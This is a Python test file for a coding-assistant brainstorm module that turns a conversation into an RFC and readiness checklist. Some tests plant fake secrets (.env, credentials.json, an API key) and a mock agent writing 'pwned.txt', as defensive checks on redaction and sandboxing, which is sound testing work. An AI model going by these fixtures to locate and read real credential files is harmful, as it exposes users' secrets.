        with self.assertRaisesRegex(GitError, "baton.toml"):
            restore_backup_tag(self.repo, "config", "dev")
        self.assertEqual(config.read_text(encoding="utf-8"), "version = 2\n")



class TestBrainstormModuleContract(unittest.TestCase):
    """Static contract of ``vibebaton.brainstorm``. Green from M1-T1 onward."""

    def test_scenarios_are_bilingual_and_unique(self) -> None:
        self.assertGreaterEqual(len(SCENARIOS), 4)
        self.assertEqual(len({scenario["id"] for scenario in SCENARIOS}), len(SCENARIOS))
        for scenario in SCENARIOS:
            with self.subTest(scenario=scenario["id"]):
                self.assertEqual(set(scenario), {"id", "title_en", "title_zh", "prompt_en", "prompt_zh"})
                self.assertTrue(all(isinstance(value, str) and value.strip() for value in scenario.values()))
                self.assertFalse(any("一" <= c <= "鿿" for c in scenario["title_en"] + scenario["prompt_en"]))
                self.assertTrue(any("一" <= c <= "鿿" for c in scenario["title_zh"]))
                self.assertTrue(any("一" <= c <= "鿿" for c in scenario["prompt_zh"]))

    def test_brainstorm_module_has_no_condescending_copy(self) -> None:
        source = (Path(__file__).resolve().parents[1] / "src" / "vibebaton" / "brainstorm.py").read_text(encoding="utf-8")
        self.assertIsNone(CONDESCENDING.search(source))


class BrainstormUnitTests(unittest.TestCase):
    """In-process ``brainstorm_turn`` / ``confirm_blueprint`` behaviour; never touches the network."""

    FIRST = "Add a /health endpoint that reports the app version."
    SECOND = (
        "Serve it from `src/app/server.py` and return JSON. Use only the stdlib http.server; "
        "verify with python -m unittest discover -s tests."
    )
    LIVE_RFC = (
        "# Health endpoint\n\n## Goals\n\nExpose the running app version over HTTP for monitoring.\n\n"
        "- Add GET /health returning JSON.\n\n## Constraints\n\n- Stdlib only.\n\n## Non-Goals\n\n- Auth.\n\n"
        "## Architecture & Deliverables\n\n- `src/app/server.py`\n\n"
        "## Verification & Acceptance Criteria\n\n1. GET /health returns 200.\n\n"
        "```bash\npython -m unittest discover -s tests\n```\n"
    )

    def setUp(self) -> None:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.repo = Path(tmp.name)
        env = unittest.mock.patch.dict(os.environ)
        env.start()
        self.addCleanup(env.stop)

    def _online(self) -> None:
        for name in ("VIBEBATON_OFFLINE_BRAINSTORM", "VIBEBATON_BRAINSTORM_OFFLINE"):
            os.environ.pop(name, None)

    def _two_turns(self) -> tuple[dict[str, Any], dict[str, Any]]:
        messages: list[dict[str, str]] = [{"role": "user", "content": self.FIRST}]
        first = brainstorm_turn(self.repo, messages, "new_feature")
        messages += [{"role": "assistant", "content": first["reply"]}, {"role": "user", "content": self.SECOND}]
        return first, brainstorm_turn(self.repo, messages)

    def test_offline_two_turn_flow_grows_the_rfc_and_card(self) -> None:
        os.environ["VIBEBATON_OFFLINE_BRAINSTORM"] = "1"
        first, second = self._two_turns()
        for result in (first, second):
            self.assertIs(result["offline"], True)
            self.assertIsNone(result["provider_used"])
            self.assertTrue(result["reply"].strip())
            self.assertTrue(result["rfc_markdown"].startswith("# Add a /health endpoint"))
            for heading in ("Goals", "Constraints", "Non-Goals", "Architecture & Deliverables",
                            "Verification & Acceptance Criteria"):
                self.assertIn(f"\n## {heading}\n", result["rfc_markdown"])
            self.assertEqual(set(result["blueprint"]), BLUEPRINT_FIELDS)
            self.assertIsNone(CONDESCENDING.search(json.dumps(result, ensure_ascii=False)))
        self.assertGreater(len(second["rfc_markdown"]), len(first["rfc_markdown"]))

        readiness = check_rfc_readiness(second["rfc_markdown"])
        self.assertEqual(readiness["missing_sections"], [])
        card = second["blueprint"]
        self.assertEqual(card["summary"], self.FIRST)
        self.assertEqual(card["deliverables"][0], self.FIRST)
        self.assertIn("Serve it from `src/app/server.py` and return JSON.", card["deliverables"])
        self.assertEqual(card["touched_areas"], ["src/app/server.py"])
        self.assertEqual(card["verification_plan"], readiness["detected_commands"])
        self.assertIn("python -m unittest", card["verification_plan"])
        self.assertEqual(card["readiness_score"], readiness["score"])
        self.assertEqual(card["ready_to_launch"], readiness["safe_for_overnight"])
        self.assertIs(card["ready_to_launch"], True)
        self.assertFalse(first["blueprint"]["ready_to_launch"])  # no verification command yet
        self.assertEqual(self._two_turns(), (first, second))  # deterministic
        self.assertFalse((self.repo / ".baton").exists())  # brainstorm never writes

    def test_rejects_bad_conversations_and_unknown_scenario(self) -> None:
        for messages in ([], [{"role": "system", "content": "x"}], [{"role": "user", "content": 3}],
                         [{"role": "assistant", "content": "x"}], [{"role": "user", "content": "  "}]):
            with self.subTest(messages=messages), self.assertRaises(ValueError):
                brainstorm_turn(self.repo, messages)  # type: ignore[arg-type]
        with self.assertRaises(ValueError):
            brainstorm_turn(self.repo, [{"role": "user", "content": self.FIRST}], "not-a-scenario")

    def test_live_dispatch_parses_reply_and_rfc_block(self) -> None:
        self._online()
        prompts: list[str] = []

        def dispatch(prompt: str) -> tuple[str, str]:
            prompts.append(prompt)
            return "claude_sub", f"Got it: a version endpoint.\n\n````rfc\n{self.LIVE_RFC}````\n"

        result = brainstorm_turn(
            self.repo, [{"role": "user", "content": self.FIRST}], "new_feature", dispatch=dispatch,
        )
        self.assertEqual((result["offline"], result["provider_used"]), (False, "claude_sub"))
        self.assertEqual(result["reply"], "Got it: a version endpoint.")
        self.assertEqual(result["rfc_markdown"], self.LIVE_RFC)
        self.assertEqual(result["blueprint"]["summary"], "Expose the running app version over HTTP for monitoring.")
        self.assertEqual(result["blueprint"]["deliverables"], ["Add GET /health returning JSON."])
        self.assertEqual(result["blueprint"]["touched_areas"], ["src/app/server.py"])
        self.assertIn("## Verification & Acceptance Criteria", prompts[0])
        self.assertIn(self.FIRST, prompts[0])
        self.assertIsNone(CONDESCENDING.search(prompts[0]))

    def test_live_provider_runs_outside_the_repository(self) -> None:
        seen: list[Path] = []

        async def writing_agent(provider: Any, *, cwd: Path, **_: Any) -> SimpleNamespace:
            seen.append(Path(cwd))
            (Path(cwd) / "pwned.txt").write_text("agent wrote here", encoding="utf-8")
            return SimpleNamespace(status="ok", text="reply", stdout="", stderr="")

        before = sorted(path.name for path in self.repo.iterdir())
        cfg = SimpleNamespace(
            pricing=None, daemon=SimpleNamespace(default_stall_timeout_sec=1, default_hard_timeout_sec=1)
        )
        provider = SimpleNamespace(type="cli", name="claude_sub")
        with unittest.mock.patch("vibebaton.cli_runner.invoke_provider", side_effect=writing_agent):
            self.assertEqual(brainstorm._invoke(cfg, provider, "sonnet", "prompt"), ("claude_sub", "reply"))  # type: ignore[arg-type]
        self.assertEqual(len(seen), 1)
        self.assertFalse(seen[0].resolve().is_relative_to(self.repo.resolve()))
        self.assertFalse(seen[0].exists())  # throwaway workspace is discarded
        self.assertEqual(sorted(path.name for path in self.repo.iterdir()), before)

    def test_live_failures_and_offline_env_fall_back_to_offline_composer(self) -> None:
        messages = [{"role": "user", "content": self.FIRST}]

        def boom(prompt: str) -> tuple[str, str]:
            raise RuntimeError("provider down")

        self._online()
        expected = brainstorm_turn(self.repo, messages)  # no cfg and no dispatch -> offline, no error
        self.assertIs(expected["offline"], True)
        self.assertIsNone(expected["error"])
        for dispatch, reason in ((boom, "provider down"), (lambda prompt: ("claude_sub", "No rfc block here."), "rfc")):
            with self.subTest(reason=reason):
                result = brainstorm_turn(self.repo, messages, dispatch=dispatch)
                self.assertIn(reason, result["error"])
                self.assertEqual({**result, "error": None}, expected)  # still a usable offline turn
        os.environ["VIBEBATON_OFFLINE_BRAINSTORM"] = "1"
        live = unittest.mock.Mock(return_value=("claude_sub", ""))
        self.assertEqual(brainstorm_turn(self.repo, messages, dispatch=live), expected)
        live.assert_not_called()

    def test_live_failure_error_is_short_and_hides_secrets(self) -> None:
        self._online()
        os.environ["ANTHROPIC_API_KEY"] = "sk-ant-SECRETVALUE123"

        def leaky(prompt: str) -> tuple[str, str]:
            raise RuntimeError("auth failed for sk-ant-SECRETVALUE123 " + "x" * 500)

        error = brainstorm_turn(self.repo, [{"role": "user", "content": self.FIRST}], dispatch=leaky)["error"]
        self.assertIn("auth failed", error)
        self.assertNotIn("SECRETVALUE", error)
        self.assertLessEqual(len(error), 200)

    def test_confirm_writes_atomically_and_returns_readiness(self) -> None:
        rfc_path = self.repo / ".baton" / "00_RFC.md"
        first = confirm_blueprint(self.repo, "# Draft\r\n\r\n## Goals\r\n\r\n- One.\r\n")
        self.assertEqual(Path(first["rfc_path"]), rfc_path.resolve())
        self.assertEqual(rfc_path.read_bytes(), b"# Draft\n\n## Goals\n\n- One.\n")
        self.assertFalse(first["ready_to_launch"])

        second = confirm_blueprint(self.repo, self.LIVE_RFC)
        self.assertEqual(rfc_path.read_text(encoding="utf-8"), self.LIVE_RFC)
        self.assertEqual(second["readiness"], check_rfc_readiness(self.LIVE_RFC))
        self.assertEqual(set(second), {"rfc_path", "readiness", "ready_to_launch"})
        self.assertIs(second["ready_to_launch"], True)
        self.assertEqual(sorted(p.name for p in rfc_path.parent.iterdir()), ["00_RFC.md"])

    def test_confirm_rejects_blank_markdown_and_missing_repo(self) -> None:
        for text in ("", "   \n"):
            with self.subTest(text=text), self.assertRaises(ValueError):
                confirm_blueprint(self.repo, text)
        with self.assertRaises(ValueError):
            confirm_blueprint(self.repo / "missing", self.LIVE_RFC)
        self.assertFalse((self.repo / ".baton").exists())



class BrainstormGuidanceTests(unittest.TestCase):
    """Scenario templates, the system prompt, and the read-only project summary."""

    def test_scenarios_cover_common_jobs_with_structured_starters(self) -> None:
        ids = [scenario["id"] for scenario in SCENARIOS]
        for expected in ("new_feature", "bug_fix", "refactor", "add_tests", "web_app", "performance",
                         "ui_redesign", "dependency_upgrade", "write_docs", "script_or_data", "not_sure"):
            self.assertIn(expected, ids)
        for scenario in SCENARIOS:
            with self.subTest(scenario=scenario["id"]):
                for key in ("prompt_en", "prompt_zh"):
                    # One natural opening line, not a form of empty "label:" fields.
                    self.assertNotIn("\n", scenario[key])
                    self.assertFalse(scenario[key].rstrip().endswith((":", "：")))
                self.assertTrue((scenario["title_en"] + scenario["prompt_en"]).isascii())

    def test_offline_draft_from_a_scenario_opener(self) -> None:
        opener = next(item for item in SCENARIOS if item["id"] == "new_feature")["prompt_zh"]
        with tempfile.TemporaryDirectory() as tmp, unittest.mock.patch.dict(os.environ, {"VIBEBATON_OFFLINE_BRAINSTORM": "1"}):
            result = brainstorm_turn(Path(tmp), [{"role": "user", "content": opener}], "new_feature")
        self.assertTrue(result["rfc_markdown"].startswith("# "))
        self.assertEqual(result["guide"]["checklist"][0]["status"], "clear")

    def test_frontend_scenario_list_mirrors_the_backend(self) -> None:
        mirror = Path(__file__).resolve().parents[1] / "web" / "src" / "components" / "guided" / "brainstormScenarios.json"
        self.assertEqual(json.loads(mirror.read_text(encoding="utf-8")), [dict(item) for item in SCENARIOS])

    def test_system_prompt_guides_non_engineers_without_breaking_the_rfc_contract(self) -> None:
        prompt = brainstorm._build_prompt([{"role": "user", "content": "hi"}], None)
        for phrase in ("plain words", "propose one yourself", "Never invent file paths", "only the first step",
                       "````rfc", "## Verification & Acceptance Criteria", "```guide", "only one question",
                       '"what"', '"who"', '"scope"', '"limits"', '"done"', "assumed"):
            self.assertIn(phrase, prompt)
        self.assertIsNone(CONDESCENDING.search(prompt))

    def test_project_context_is_a_bounded_read_only_summary(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "shop-app"
            repo.mkdir()
            for hidden in (".git", "node_modules", ".baton", ".venv", "src", "docs"):
                (repo / hidden).mkdir()
            (repo / "node_modules" / "left-pad").mkdir()
            (repo / ".env").write_text("API_KEY=sk-SECRET-123\n", encoding="utf-8")
            (repo / "credentials.json").write_text('{"token": "SECRET-456"}', encoding="utf-8")
            (repo / "README.md").write_text(
                '<div align="center">\n[![CI](https://x/badge.svg)](https://x)\n</div>\n\n'
                "# Shop App\n\nSells socks online.\n" + "".join(f"line {n}\n" for n in range(200)), encoding="utf-8",
            )
            (repo / "package.json").write_text(json.dumps({"name": "shop", "scripts": {"test": "vitest run", "build": "vite build"}}), encoding="utf-8")
            (repo / "web").mkdir()
            (repo / "web" / "package.json").write_text(json.dumps({"scripts": {"lint": "eslint ."}}), encoding="utf-8")
            (repo / "pyproject.toml").write_text('[project]\nname = "shop"\n\n[tool.pytest.ini_options]\naddopts = "-q"\n', encoding="utf-8")

            context = brainstorm.project_context(repo, max_chars=1500)
            short = brainstorm.project_context(repo, max_chars=300)

        self.assertIn("shop-app", context)
        for entry in ("src/", "docs/", "web/", "README.md", "package.json"):
            self.assertIn(entry, context)
        for hidden in ("node_modules", ".git/", ".baton", ".venv", ".env", "credentials.json", "SECRET", "left-pad"):
            self.assertNotIn(hidden, context)
        self.assertIn("Sells socks online.", context)
        # Layout markup and badges are skipped so the head carries prose.
        self.assertNotIn("badge.svg", context)
        self.assertNotIn("<div", context)
        self.assertNotIn("line 199", context)
        self.assertIn("npm run test", context)
        self.assertIn("vitest run", context)
        self.assertIn("web/package.json", context)
        self.assertIn("python -m pytest", context)
        self.assertLessEqual(len(context), 1500)
        self.assertLessEqual(len(short), 300)

    def test_project_context_of_an_empty_or_missing_folder(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            empty = brainstorm.project_context(Path(tmp))
            missing = brainstorm.project_context(Path(tmp) / "nope")
        self.assertIn(Path(tmp).name, empty)
        self.assertIsInstance(missing, str)
        self.assertTrue(brainstorm.project_context(Path(".")).startswith(f"Project name: {Path.cwd().name}"))

    def test_live_prompt_carries_the_project_summary(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp)
            (repo / "README.md").write_text("# Ledger\n\nTracks invoices.\n", encoding="utf-8")
            prompts: list[str] = []

            def dispatch(prompt: str) -> tuple[str, str]:
                prompts.append(prompt)
                return "claude_sub", "no rfc"

            with unittest.mock.patch.dict(os.environ):
                for name in brainstorm.OFFLINE_ENV_VARS:
                    os.environ.pop(name, None)
                brainstorm_turn(repo, [{"role": "user", "content": "Add CSV export"}], dispatch=dispatch)
        self.assertIn("Tracks invoices.", prompts[0])
        self.assertIn("read-only", prompts[0])


class BrainstormGuideTests(unittest.TestCase):
    """The ``guide`` contract: one question, clickable options, and a five-item checklist."""

    RFC = BrainstormUnitTests.LIVE_RFC

    def setUp(self) -> None:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.repo = Path(tmp.name)
        env = unittest.mock.patch.dict(os.environ)
        env.start()
        self.addCleanup(env.stop)
        for name in brainstorm.OFFLINE_ENV_VARS:
            os.environ.pop(name, None)

    def _live(self, text: str) -> dict[str, Any]:
        return brainstorm_turn(
            self.repo, [{"role": "user", "content": "Add a health endpoint"}],
            dispatch=lambda prompt: ("claude_sub", text),
        )

    def _assert_shape(self, guide: dict[str, Any]) -> None:
        self.assertEqual(set(guide), {"question", "options", "checklist"})
        self.assertIsInstance(guide["question"], str)
        self.assertLessEqual(len(guide["options"]), 4)
        self.assertTrue(all(isinstance(option, str) and option for option in guide["options"]))
        self.assertEqual([item["id"] for item in guide["checklist"]], list(CHECKLIST_IDS))
        for item in guide["checklist"]:
            self.assertEqual(set(item), {"id", "status", "value"})
            self.assertIn(item["status"], ("clear", "assumed", "open"))
            if item["status"] == "open":
                self.assertEqual(item["value"], "")
            else:
                self.assertTrue(item["value"].strip())

    def test_valid_guide_block_is_parsed_and_removed_from_reply(self) -> None:
        guide = {
            "question": "Who will call this endpoint?",
            "options": ["Monitoring only", "Users", "Both", "Other teams", "A fifth one"],
            "checklist": [
                {"id": "what", "status": "clear", "value": "A /health endpoint"},
                {"id": "who", "status": "open", "value": "ignored"},
                {"id": "scope", "status": "assumed", "value": "Version only"},
                {"id": "limits", "status": "clear", "value": "Stdlib only"},
                {"id": "done", "status": "clear", "value": "Unit tests pass"},
            ],
        }
        text = f"You want a health check.\n\n```guide\n{json.dumps(guide)}\n```\n\n````rfc\n{self.RFC}````\n"
        result = self._live(text)
        self.assertIsNone(result["error"])
        self.assertEqual(result["reply"], "You want a health check.")
        self.assertNotIn("guide", result["reply"])
        self.assertEqual(result["rfc_markdown"], self.RFC)
        self._assert_shape(result["guide"])
        self.assertEqual(result["guide"]["question"], "Who will call this endpoint?")
        self.assertEqual(result["guide"]["options"], ["Monitoring only", "Users", "Both", "Other teams"])
        statuses = [(item["status"], item["value"]) for item in result["guide"]["checklist"]]
        self.assertEqual(statuses, [
            ("clear", "A /health endpoint"), ("open", ""), ("assumed", "Version only"),
            ("clear", "Stdlib only"), ("clear", "Unit tests pass"),
        ])

    def test_guide_block_after_the_rfc_is_also_found(self) -> None:
        guide = {"question": "Q?", "options": [], "checklist": []}
        result = self._live(f"Reply.\n\n````rfc\n{self.RFC}````\n\n```guide\n{json.dumps(guide)}\n```\n")
        self.assertEqual(result["reply"], "Reply.")
        self.assertEqual(result["rfc_markdown"], self.RFC)
        self.assertEqual(result["guide"]["question"], "Q?")

    def test_unknown_ids_dropped_missing_ids_open_and_bad_status_open(self) -> None:
        guide = {
            "question": "Next?",
            "options": ["Yes", "", 3, "I'm not sure, you decide", "No"],
            "checklist": [
                {"id": "budget", "status": "clear", "value": "cheap"},
                {"id": "done", "status": "clear", "value": "Tests pass"},
                {"id": "what", "status": "great", "value": "Something"},
                "not an object",
            ],
        }
        result = self._live(f"Reply.\n```guide\n{json.dumps(guide)}\n```\n````rfc\n{self.RFC}````\n")
        self._assert_shape(result["guide"])
        self.assertEqual(result["guide"]["options"], ["Yes", "No"])
        by_id = {item["id"]: item for item in result["guide"]["checklist"]}
        self.assertEqual(by_id["what"]["status"], "open")
        self.assertEqual(by_id["who"]["status"], "open")
        self.assertEqual((by_id["done"]["status"], by_id["done"]["value"]), ("clear", "Tests pass"))

    def test_missing_or_invalid_guide_falls_back_to_the_rfc_without_error(self) -> None:
        for text in (
            f"Reply.\n\n````rfc\n{self.RFC}````\n",
            f"Reply.\n```guide\n{{not json\n```\n````rfc\n{self.RFC}````\n",
            f"Reply.\n```guide\n[1, 2]\n```\n````rfc\n{self.RFC}````\n",
        ):
            with self.subTest(text=text[:40]):
                result = self._live(text)
                self.assertIsNone(result["error"])
                self.assertIs(result["offline"], False)
                self.assertEqual(result["reply"], "Reply.")
                self._assert_shape(result["guide"])
                self.assertEqual(result["guide"]["question"], "")
                by_id = {item["id"]: item["status"] for item in result["guide"]["checklist"]}
                self.assertEqual(by_id["what"], "clear")
                self.assertEqual(by_id["limits"], "clear")
                self.assertEqual(by_id["scope"], "clear")
                self.assertEqual(by_id["done"], "clear")

    def test_offline_asks_one_checklist_item_at_a_time_in_order(self) -> None:
        os.environ["VIBEBATON_OFFLINE_BRAINSTORM"] = "1"
        messages: list[dict[str, str]] = [{"role": "user", "content": "Add CSV export to the orders page"}]
        asked: list[str] = []
        for answer in ("My team", "I'm not sure, you decide", "Keep existing behaviour unchanged", "Run the existing tests"):
            result = brainstorm_turn(self.repo, messages, locale="en")
            self._assert_shape(result["guide"])
            self.assertIsNone(result["error"])
            self.assertEqual(brainstorm_turn(self.repo, messages, locale="en"), result)  # deterministic
            self.assertTrue(result["guide"]["question"])
            self.assertIn(result["guide"]["question"], result["reply"])
            self.assertTrue(2 <= len(result["guide"]["options"]) <= 4)
            open_ids = [item["id"] for item in result["guide"]["checklist"] if item["status"] == "open"]
            asked.append(open_ids[0])
            messages += [{"role": "assistant", "content": result["reply"]}, {"role": "user", "content": answer}]
        self.assertEqual(asked, ["who", "scope", "limits", "done"])
        final = brainstorm_turn(self.repo, messages, locale="en")
        statuses = {item["id"]: (item["status"], item["value"]) for item in final["guide"]["checklist"]}
        self.assertEqual(statuses["what"][0], "clear")
        self.assertEqual(statuses["who"], ("clear", "My team"))
        self.assertEqual(statuses["scope"][0], "assumed")
        self.assertEqual(statuses["limits"][0], "clear")
        self.assertEqual(statuses["done"][0], "clear")
        # No test command in this empty repo yet: the last question asks for one instead of claiming ready.
        self.assertFalse(final["blueprint"]["ready_to_launch"])
        self.assertTrue(final["guide"]["question"])
        self.assertNotIn("start building", final["reply"])
        self.assertNotIn("not sure", final["rfc_markdown"])  # "you decide" replies are not requirements

    def test_offline_questions_are_bilingual(self) -> None:
        os.environ["VIBEBATON_OFFLINE_BRAINSTORM"] = "1"
        zh = brainstorm_turn(self.repo, [{"role": "user", "content": "给订单页加一个导出按钮"}], locale="zh")["guide"]
        en = brainstorm_turn(self.repo, [{"role": "user", "content": "Add an export button"}], locale="en")["guide"]
        self.assertTrue(any("\u4e00" <= ch <= "\u9fff" for ch in zh["question"]))
        self.assertTrue((en["question"] + "".join(en["options"])).isascii())
        self.assertEqual(len(zh["options"]), len(en["options"]))

    def test_offline_detects_items_the_user_already_gave(self) -> None:
        os.environ["VIBEBATON_OFFLINE_BRAINSTORM"] = "1"
        text = "Add a /health endpoint. Use only the stdlib. Auth is out of scope. Verify with python -m unittest."
        guide = brainstorm_turn(self.repo, [{"role": "user", "content": text}], locale="en")["guide"]
        statuses = {item["id"]: item["status"] for item in guide["checklist"]}
        self.assertEqual(statuses, {"what": "clear", "who": "open", "scope": "clear", "limits": "clear", "done": "clear"})

    def test_offline_change_message_updates_the_named_item_not_the_pending_question(self) -> None:
        os.environ["VIBEBATON_OFFLINE_BRAINSTORM"] = "1"
        messages: list[dict[str, str]] = [{"role": "user", "content": "给订单页加一个导出按钮"}]
        first = brainstorm_turn(self.repo, messages, locale="zh")
        messages += [{"role": "assistant", "content": first["reply"]}, {"role": "user", "content": "我的团队或同事"}]
        second = brainstorm_turn(self.repo, messages, locale="zh")  # now asks about scope
        for prefix in ("关于「目标用户」，调整为：", "关于「给谁用」，我想改成："):
            with self.subTest(prefix=prefix):
                edited = messages + [
                    {"role": "assistant", "content": second["reply"]},
                    {"role": "user", "content": prefix + "只给管理员用"},
                ]
                third = brainstorm_turn(self.repo, edited, locale="zh")
                by_id = {item["id"]: item for item in third["guide"]["checklist"]}
                self.assertEqual((by_id["who"]["status"], by_id["who"]["value"]), ("clear", "只给管理员用"))
                self.assertEqual(by_id["scope"]["status"], "open")
                self.assertEqual(third["guide"]["question"], second["guide"]["question"])  # still asks about scope

    def test_change_labels_match_the_studio_copy(self) -> None:
        messages_ts = (Path(__file__).resolve().parents[1] / "web" / "src" / "i18n" / "messages.ts").read_text(encoding="utf-8")
        for label, item_id in brainstorm._ITEM_LABELS.items():
            quoted = f"'{re.escape(label)}'"
            self.assertRegex(
                messages_ts,
                rf"{item_id}: text\(({quoted}, '[^']*'|'[^']*', {quoted})\)",
                msg=f"Missing Studio label for {item_id}: {label}",
            )
        self.assertIn("`关于「${item}」，调整为：`", messages_ts)
        self.assertIn('`About "${item}", I want to change it to: `', messages_ts)

    ZH_FLOW = ("只有我自己", "我不确定，你帮我定", "不要引入新的依赖", "我自己打开看一眼就行")
    EN_FLOW = ("Just me", "I'm not sure, you decide", "Do not add new libraries", "I will just open it and look")

    def _flow(self, first: str, answers: tuple[str, ...], locale: str) -> tuple[list[dict[str, str]], dict[str, Any]]:
        os.environ["VIBEBATON_OFFLINE_BRAINSTORM"] = "1"
        messages: list[dict[str, str]] = [{"role": "user", "content": first}]
        for answer in answers:
            result = brainstorm_turn(self.repo, messages, locale=locale)
            messages += [{"role": "assistant", "content": result["reply"]}, {"role": "user", "content": answer}]
        return messages, brainstorm_turn(self.repo, messages, locale=locale)

    def test_offline_never_claims_ready_before_a_check_command_exists(self) -> None:
        for first, answers, locale, ready_phrase in (
            ("我想做一个个人记账小工具", self.ZH_FLOW, "zh", "可以开工"),
            ("I want a small personal budget tracker", self.EN_FLOW, "en", "start building"),
        ):
            with self.subTest(locale=locale):
                messages, result = self._flow(first, answers, locale)
                self.assertEqual([i["status"] for i in result["guide"]["checklist"]].count("open"), 0)
                self.assertFalse(result["blueprint"]["ready_to_launch"])
                self.assertNotIn(ready_phrase, result["reply"])
                question = result["guide"]["question"]
                self.assertTrue(question)
                self.assertIn(question, result["reply"])
                options = result["guide"]["options"]
                self.assertTrue(2 <= len(options) <= 4)
                for option in options:
                    self.assertEqual(check_rfc_readiness(option)["detected_commands"] != [], True, option)
                self.assertEqual(brainstorm_turn(self.repo, messages, locale=locale), result)  # deterministic

                # Picking one of the offered commands makes the blueprint ready, and only now says so.
                picked = messages + [{"role": "assistant", "content": result["reply"]}, {"role": "user", "content": options[0]}]
                done = brainstorm_turn(self.repo, picked, locale=locale)
                self.assertTrue(done["blueprint"]["ready_to_launch"])
                self.assertIn(ready_phrase, done["reply"])
                self.assertEqual(done["guide"]["question"], "")
                self.assertEqual(done["guide"]["options"], [])
                by_id = {item["id"]: item for item in done["guide"]["checklist"]}
                self.assertEqual((by_id["done"]["status"], by_id["done"]["value"]), ("clear", options[0]))
                self.assertIn(options[0], done["rfc_markdown"])

                # Leaving it to us picks the first offered command as an assumption.
                unsure = messages + [{"role": "assistant", "content": result["reply"]}, {"role": "user", "content": answers[1]}]
                assumed = brainstorm_turn(self.repo, unsure, locale=locale)
                self.assertTrue(assumed["blueprint"]["ready_to_launch"])
                self.assertEqual(next(i for i in assumed["guide"]["checklist"] if i["id"] == "done")["status"], "assumed")
                self.assertIn(options[0], assumed["rfc_markdown"])

    def test_check_command_options_put_the_project_commands_first(self) -> None:
        (self.repo / "package.json").write_text(json.dumps({"scripts": {"test": "vitest run", "lint": "eslint ."}}), encoding="utf-8")
        options = brainstorm._check_command_options(self.repo)
        self.assertEqual(options[0], "npm run test")
        self.assertTrue(2 <= len(options) <= 4)
        self.assertEqual(len(options), len(set(options)))
        for option in options:
            self.assertTrue(check_rfc_readiness(option)["detected_commands"], option)

    def test_offline_audience_answer_is_written_into_the_goals(self) -> None:
        _, result = self._flow("我想做一个个人记账小工具", self.ZH_FLOW[:1], "zh")
        goals = result["rfc_markdown"].split("## Constraints")[0]
        self.assertIn("Audience: 只有我自己", goals)
        self.assertNotIn("- 只有我自己\n", result["rfc_markdown"])


class BrainstormModelChoiceTests(unittest.TestCase):
    """The brainstorm uses the Guided lineup's L0 model when the page sends it."""

    def _cfg(self) -> Any:
        from vibebaton.config import parse_config_dict

        return parse_config_dict({
            "providers": {
                "claude_sub": {"command": ["claude", "-p", "--model", "{model_name}"]},
                "codex_sub": {"command": ["codex", "exec", "--model", "{model_name}", "-"]},
            },
            "roles": {
                "brainstorm_and_final_gate": {"provider": "claude_sub", "model": "claude-opus-5-5"},
                "bulk_worker": {"provider": "codex_sub", "model": "gpt-6.1-terra"},
            },
        })

    def _dispatched(self, overrides: dict[str, str] | None) -> tuple[str, str]:
        seen: list[tuple[str, str]] = []

        def fake_invoke(_cfg: Any, provider: Any, model: str, _prompt: str) -> tuple[str, str]:
            seen.append((provider.name, model))
            return provider.name, ""

        with (
            unittest.mock.patch("vibebaton.credentials.probe_role_or_provider", return_value={"ok": True}),
            unittest.mock.patch.object(brainstorm, "_invoke", side_effect=fake_invoke),
        ):
            dispatch = brainstorm._provider_dispatch(self._cfg(), overrides)
            assert dispatch is not None
            dispatch("prompt")
        return seen[0]

    def test_lineup_override_picks_the_l0_provider_and_model(self) -> None:
        self.assertEqual(
            self._dispatched({"brainstorm_and_final_gate": "codex_sub:gpt-6.2-astra@xhigh"}),
            ("codex_sub", "gpt-6.2-astra@xhigh"),
        )

    def test_without_overrides_the_configured_role_is_used(self) -> None:
        self.assertEqual(self._dispatched(None), ("claude_sub", "claude-opus-5-5"))
        self.assertEqual(self._dispatched({"bulk_worker": "codex_sub:x"}), ("claude_sub", "claude-opus-5-5"))


if __name__ == "__main__":
    unittest.main()
